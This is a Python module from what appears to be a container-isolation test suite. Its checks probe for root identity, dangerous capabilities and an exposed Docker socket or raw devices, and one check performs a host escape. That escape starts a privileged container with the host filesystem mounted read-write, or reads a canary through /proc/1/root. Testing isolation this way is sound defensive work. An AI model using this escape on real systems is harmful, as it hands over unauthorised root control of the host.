"""Privilege attacks: root identity, sensitive interfaces, host escape."""
from __future__ import annotations

import json
import time

import docker_api
from context import ESCAPE_PROOF_FILE, AttackContext, read_text, sh_quote

CATEGORY = "PRIV"

_PROBE = r'''
import errno, json, os, socket

CAP_SYS_ADMIN = 21
CAP_SYS_PTRACE = 19
CAP_SYS_MODULE = 16
CAP_SYS_RAWIO = 17
CAP_MKNOD = 27
CAP_NET_ADMIN = 12
CAP_DAC_READ_SEARCH = 2
NAMES = {
    CAP_DAC_READ_SEARCH: "DAC_READ_SEARCH",
    CAP_NET_ADMIN: "NET_ADMIN",
    CAP_SYS_MODULE: "SYS_MODULE",
    CAP_SYS_RAWIO: "SYS_RAWIO",
    CAP_SYS_PTRACE: "SYS_PTRACE",
    CAP_SYS_ADMIN: "SYS_ADMIN",
    CAP_MKNOD: "MKNOD",
}


def err_name(exc):
    return errno.errorcode.get(getattr(exc, "errno", None), str(exc))


def open_probe(path, flags):
    try:
        fd = os.open(path, flags)
        os.close(fd)
        return {"accessible": True, "error": None}
    except OSError as exc:
        return {"accessible": False, "error": err_name(exc)}


def sock_probe(path):
    sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    sock.settimeout(1.0)
    try:
        sock.connect(path)
        return {"accessible": True, "error": None}
    except OSError as exc:
        return {"accessible": False, "error": err_name(exc)}
    finally:
        sock.close()


def read(path):
    try:
        return open(path, encoding="utf-8", errors="replace").read()
    except OSError:
        return ""


caps = 0
for line in read("/proc/self/status").splitlines():
    if line.startswith("CapEff:"):
        caps = int(line.split()[1], 16)
        break
docker = {p: sock_probe(p) for p in ("/var/run/docker.sock", "/run/docker.sock")}
kvm = open_probe("/dev/kvm", os.O_RDWR)
mem = open_probe("/dev/mem", os.O_RDWR)
kmsg = open_probe("/dev/kmsg", os.O_WRONLY)

cmdline = read("/proc/cmdline")
product = read("/sys/class/dmi/id/product_name").strip()
vm = (
    "app-init" in cmdline
    or "LAB_VULN" in cmdline
    or "firecracker" in product.lower()
    or os.path.exists("/dev/vdb")
)

docker_ok = any(v["accessible"] for v in docker.values())
devices_ok = kvm["accessible"] or mem["accessible"] or kmsg["accessible"]
admin_cap = bool(caps & (1 << CAP_SYS_ADMIN))
accessible = docker_ok or ((not vm) and (devices_ok or admin_cap))
held = [name for bit, name in NAMES.items() if caps & (1 << bit)]

print(json.dumps({
    "vm": vm,
    "docker_sock": docker,
    "kvm": kvm,
    "mem": mem,
    "kmsg": kmsg,
    "cap_eff": hex(caps),
    "dangerous_caps": held,
    "accessible": accessible,
}))
'''


def priv_01(ctx: AttackContext) -> dict:
    started = time.monotonic()
    result = ctx.exec(
        "printf '__uid__=%s\\n' \"$(id -u)\"; id 2>/dev/null; "
        "command -v sudo >/dev/null 2>&1 && sudo -n true 2>&1 || echo no-sudo",
        timeout=15,
    )
    uid = None
    for line in result.output.splitlines():
        if line.startswith("__uid__="):
            try:
                uid = int(line.split("=", 1)[1])
            except ValueError:
                uid = None
            break
    succeeded = uid == 0
    evidence = "running as root" if succeeded else f"unprivileged (uid={uid})"
    return ctx.report("PRIV-01", CATEGORY, succeeded, evidence,
                      {"uid": uid, "output": result.output[-300:]}, started)


def priv_02(ctx: AttackContext) -> dict:
    started = time.monotonic()
    result = ctx.exec_python(_PROBE, timeout=20)
    try:
        info = json.loads(result.stdout.strip().splitlines()[-1])
    except (ValueError, IndexError):
        info = {"error": result.output[-300:]}
    succeeded = bool(info.get("accessible"))
    if succeeded:
        evidence = "sensitive host interface accessible"
        if info.get("dangerous_caps"):
            evidence += f" (caps: {', '.join(info['dangerous_caps'])})"
    elif info.get("vm"):
        evidence = "guest-local interfaces only (separate kernel)"
    else:
        evidence = "no sensitive interface reachable"
    return ctx.report("PRIV-02", CATEGORY, succeeded, evidence, info, started)


def priv_03(ctx: AttackContext) -> dict:
    started = time.monotonic()
    token = f"ESCAPE-{int(time.time())}"
    observed = {}
    escaped = False
    host_canary = ctx.canaries.get("host", "")

    if docker_api.available(ctx):
        logs = docker_api.run_once(
            ctx,
            f"lab/{ctx.app_name}",
            ["sh", "-c",
             f"printf %s {sh_quote(token)} > /host/opt/lab/escape_proof.txt "
             f"&& cat /host/opt/lab/escape_proof.txt"],
            ["/:/host:rw"],
            timeout=30,
            user="0",
            privileged=True,
        )
        observed["docker-socket"] = logs[-300:]
        if token in read_text(ESCAPE_PROOF_FILE) or token in logs:
            escaped = True
        try:
            ESCAPE_PROOF_FILE.unlink()
        except OSError:
            pass
        if host_canary and host_canary in logs:
            escaped = True
    else:
        probe = ctx.exec(
            "cat /opt/lab/host_canary.txt 2>/dev/null; "
            "cat /proc/1/root/opt/lab/host_canary.txt 2>/dev/null",
            timeout=15,
        )
        observed["guest-probe"] = probe.output[-300:]
        if host_canary and host_canary in probe.output:
            escaped = True

    evidence = (
        "host filesystem modified or host canary read" if escaped
        else "host escape blocked"
    )
    return ctx.report("PRIV-03", CATEGORY, escaped, evidence, observed, started)


TESTS = {
    "PRIV-01": priv_01,
    "PRIV-02": priv_02,
    "PRIV-03": priv_03,
}
